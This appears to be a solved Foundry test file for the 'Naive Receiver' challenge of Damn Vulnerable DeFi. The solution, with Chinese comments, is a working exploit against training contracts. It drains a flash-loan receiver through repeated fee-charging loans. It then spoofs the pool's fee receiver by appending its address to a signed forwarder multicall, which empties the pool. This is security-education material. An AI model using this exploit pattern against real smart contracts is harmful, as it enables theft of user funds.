// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {NaiveReceiverPool, Multicall, WETH} from "../../src/naive-receiver/NaiveReceiverPool.sol";
import {FlashLoanReceiver} from "../../src/naive-receiver/FlashLoanReceiver.sol";
import {BasicForwarder} from "../../src/naive-receiver/BasicForwarder.sol";

contract NaiveReceiverChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");
    address player;
    uint256 playerPk;

    uint256 constant WETH_IN_POOL = 1000e18;
    uint256 constant WETH_IN_RECEIVER = 10e18;

    NaiveReceiverPool pool;
    WETH weth;
    FlashLoanReceiver receiver;
    BasicForwarder forwarder;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPk) = makeAddrAndKey("player");
        startHoax(deployer);

        // Deploy WETH
        weth = new WETH();

        // Deploy forwarder
        forwarder = new BasicForwarder();

        // Deploy pool and fund with ETH
        pool = new NaiveReceiverPool{value: WETH_IN_POOL}(address(forwarder), payable(weth), deployer);

        // Deploy flashloan receiver contract and fund it with some initial WETH
        receiver = new FlashLoanReceiver(address(pool));
        weth.deposit{value: WETH_IN_RECEIVER}();
        weth.transfer(address(receiver), WETH_IN_RECEIVER);

        vm.stopPrank();
    }

    function test_assertInitialState() public {
        // Check initial balances
        assertEq(weth.balanceOf(address(pool)), WETH_IN_POOL);
        assertEq(weth.balanceOf(address(receiver)), WETH_IN_RECEIVER);

        // Check pool config
        assertEq(pool.maxFlashLoan(address(weth)), WETH_IN_POOL);
        assertEq(pool.flashFee(address(weth), 0), 1 ether);
        assertEq(pool.feeReceiver(), deployer);

        // Cannot call receiver
        vm.expectRevert(bytes4(hex"48f5c3ed"));
        receiver.onFlashLoan(
            deployer,
            address(weth), // token
            WETH_IN_RECEIVER, // amount
            1 ether, // fee
            bytes("") // data
        );
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
function test_naiveReceiver() public checkSolvedByPlayer {
    // =========================================================
    // 第一步：借刀杀人 (榨干 User)
    // =========================================================
    for (uint256 i = 0; i < 10; i++) {
        pool.flashLoan(
            receiver, 
            address(weth), 
            0, 
            "0x"
        );
    }

    // =========================================================
    // 第二步：真实签名攻击 (利用 Multicall 保护伪造数据)
    // =========================================================
    
    uint256 totalAmount = weth.balanceOf(address(pool));
    
    // 1. 构造内部的 withdraw 调用 (带伪造的 FeeReceiver 尾巴)
    bytes memory innerWithdrawCall = abi.encodePacked(
        abi.encodeCall(NaiveReceiverPool.withdraw, (totalAmount, payable(recovery))),
        pool.feeReceiver() // <--- 这是我们想让 Pool 看到的尾巴
    );

    // 2. 构造外部的 multicall 调用 (这是发给 Forwarder 的 data)
    // 我们把伪造好的数据包在 multicall 数组里
    bytes[] memory calls = new bytes[](1);
    calls[0] = innerWithdrawCall;
    
    bytes memory multicallData = abi.encodeWithSignature(
    "multicall(bytes[])",
    calls
);

    // 3. 填写真实的 Request (from 必须是 Player)
    BasicForwarder.Request memory request = BasicForwarder.Request({
        from: player,                   // 必须填 Player (因为我们有私钥)
        target: address(pool),          // 目标是 Pool
        value: 0,
        gas: 1_000_000,                 // Gas 给足
        nonce: forwarder.nonces(player),// 查 Player 的 nonce
        data: multicallData,            // 发送 multicall 数据
        deadline: block.timestamp + 1 hours
    });

    // 4. 计算 EIP-712 签名 (标准流程)
    bytes32 requestTypeHash = keccak256("Request(address from,address target,uint256 value,uint256 gas,uint256 nonce,bytes data,uint256 deadline)");
    
    bytes32 structHash = keccak256(abi.encode(
        requestTypeHash,
        request.from,
        request.target,
        request.value,
        request.gas,
        request.nonce,
        keccak256(request.data), 
        request.deadline
    ));

    bytes32 digest = keccak256(abi.encodePacked(
        "\x19\x01",
        forwarder.domainSeparator(),
        structHash
    ));

    (uint8 v, bytes32 r, bytes32 s) = vm.sign(playerPk, digest);
    bytes memory signature = abi.encodePacked(r, s, v);

    // 5. 执行攻击
    // Forwarder 会在 multicallData 后面追加 Player 地址
    // 但 Pool 执行 multicall 解包后，只会运行 innerWithdrawCall (末尾是 FeeReceiver)
    bool success = forwarder.execute(request, signature);
    
    require(success, "Attack failed with valid signature");
}
    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player must have executed two or less transactions
        assertLe(vm.getNonce(player), 2);

        // The flashloan receiver contract has been emptied
        assertEq(weth.balanceOf(address(receiver)), 0, "Unexpected balance in receiver contract");

        // Pool is empty too
        assertEq(weth.balanceOf(address(pool)), 0, "Unexpected balance in pool");

        // All funds sent to recovery account
        assertEq(weth.balanceOf(recovery), WETH_IN_POOL + WETH_IN_RECEIVER, "Not enough WETH in recovery account");
    }
}
